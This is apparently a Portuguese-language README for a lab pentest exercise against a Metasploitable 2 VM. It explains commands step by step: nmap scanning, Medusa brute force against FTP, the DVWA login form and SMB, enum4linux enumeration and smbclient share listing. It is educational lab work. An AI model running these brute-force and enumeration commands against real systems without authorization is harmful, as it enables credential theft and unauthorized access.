# Desafio-RedTeam

Pentest em Ambiente de Laboratório — Kali Linux + Metasploitable 2
Este projeto documenta uma atividade prática de pentest/reconhecimento de rede realizada em ambiente 100% controlado e isolado, utilizando duas máquinas virtuais:

Atacante: Kali Linux
Alvo: Metasploitable 2 (VM intencionalmente vulnerável, criada para fins de estudo)
⚠️ Aviso: Todos os comandos abaixo foram executados apenas contra uma máquina virtual de testes (Metasploitable 2), dentro de uma rede local isolada (VirtualBox/VMware). Nunca utilize essas técnicas contra sistemas sem autorização explícita.

🎯 Objetivo
Realizar um reconhecimento inicial da máquina alvo, identificar serviços ativos, enumerar usuários/compartilhamentos e testar a robustez de credenciais em serviços como FTP, HTTP (DVWA) e SMB.

🗺️ Passo a passo
1. Escaneamento de portas e serviços (Nmap)
nmap -sV -p 21,22,80,445,139 192.168.56.102
Faz um scan nas portas mais comuns do alvo (21-FTP, 22-SSH, 80-HTTP, 445/139-SMB) e usa -sV para detectar a versão de cada serviço rodando. É o primeiro passo de reconhecimento, para saber o que está "aberto" e o que vale a pena investigar.

2. Conexão manual via FTP
ftp 192.168.56.102
Abre uma conexão FTP direta com o alvo para testar manualmente se é possível logar (inclusive com login anônimo) e verificar como o serviço responde.

3. Criação das wordlists de usuários e senhas
echo -e "user\nmsfadmin\nadmin\nroot" > user.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
Cria duas listas de texto simples (uma de usuários, outra de senhas) que serão usadas como dicionário em ataques de força bruta. Cada \n gera uma nova linha/entrada no arquivo.

4. Força bruta no FTP (Medusa)
medusa -h 192.168.56.102 -U user.txt -P pass.txt -M ftp -t 6
Usa o Medusa para testar todas as combinações de usuário/senha das listas criadas contra o serviço FTP (-M ftp), com -t 6 threads simultâneas, buscando credenciais válidas.

5. Força bruta em formulário web (DVWA via HTTP)
medusa -h 192.168.56.102 -U user.txt -P pass.txt -M http \
  -m PAGEA:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login Failed' -t 6
Mesma lógica do item anterior, mas direcionada ao formulário de login do DVWA (Damn Vulnerable Web Application). O Medusa envia cada combinação de usuário/senha no campo do formulário (^USER^/^PASS^) e identifica falhas de login pela string "Login Failed", até encontrar uma combinação que não retorne esse erro.

6. Enumeração SMB/NetBIOS (enum4linux)
enum4linux -a 192.168.56.102 | tee enum4_output.txt
Executa uma enumeração completa (-a) dos serviços SMB/NetBIOS do alvo: usuários, grupos, compartilhamentos, política de senhas, etc. O tee salva toda a saída no arquivo enum4_output.txt enquanto ainda exibe no terminal.

7. Leitura do resultado da enumeração
less enum4_output.txt
Abre o arquivo gerado no passo anterior para análise detalhada e paginada do conteúdo coletado (usuários encontrados, compartilhamentos, etc.).

8. Novas wordlists para ataque ao SMB
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
Cria listas específicas de usuários e senhas (baseadas no que foi descoberto na enumeração) para realizar um password spray direcionado ao serviço SMB.

9. Força bruta/spray no SMB (Medusa)
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
Testa as combinações das listas criadas contra o serviço SMB (-M smbnt). Os parâmetros -t 2 (threads por host) e -T 50 (hosts em paralelo) controlam a velocidade/concorrência do ataque.

10. Listagem de compartilhamentos SMB
smbclient -L 192.168.56.102 -U msfadmin
Lista (-L) todos os compartilhamentos de rede disponíveis no alvo via protocolo SMB, autenticando com o usuário msfadmin encontrado nas etapas anteriores.

🧰 Ferramentas utilizadas
Ferramenta	Função
nmap	Varredura de portas e detecção de versões de serviço
ftp	Cliente para testar conexão FTP manualmente
medusa	Força bruta / teste de credenciais (FTP, HTTP, SMB)
enum4linux	Enumeração de informações SMB/NetBIOS (usuários, shares, etc.)
smbclient	Cliente para listar/acessar compartilhamentos SMB
🖥️ Ambiente
Atacante: Kali Linux
Alvo: Metasploitable 2 (VM vulnerável para fins educacionais)
Rede: Rede interna/isolada (VirtualBox ou VMware)
📌 Observações finais
Este laboratório tem fins exclusivamente educacionais, com o objetivo de praticar conceitos de:

Reconhecimento de rede (enumeração de portas e serviços)
Testes de força bruta e robustez de credenciais
Enumeração de informações via SMB
Uso de ferramentas padrão de pentest (Nmap, Medusa, enum4linux, smbclient)
Nenhuma técnica aqui foi aplicada contra sistemas de terceiros ou fora do ambiente de laboratório.
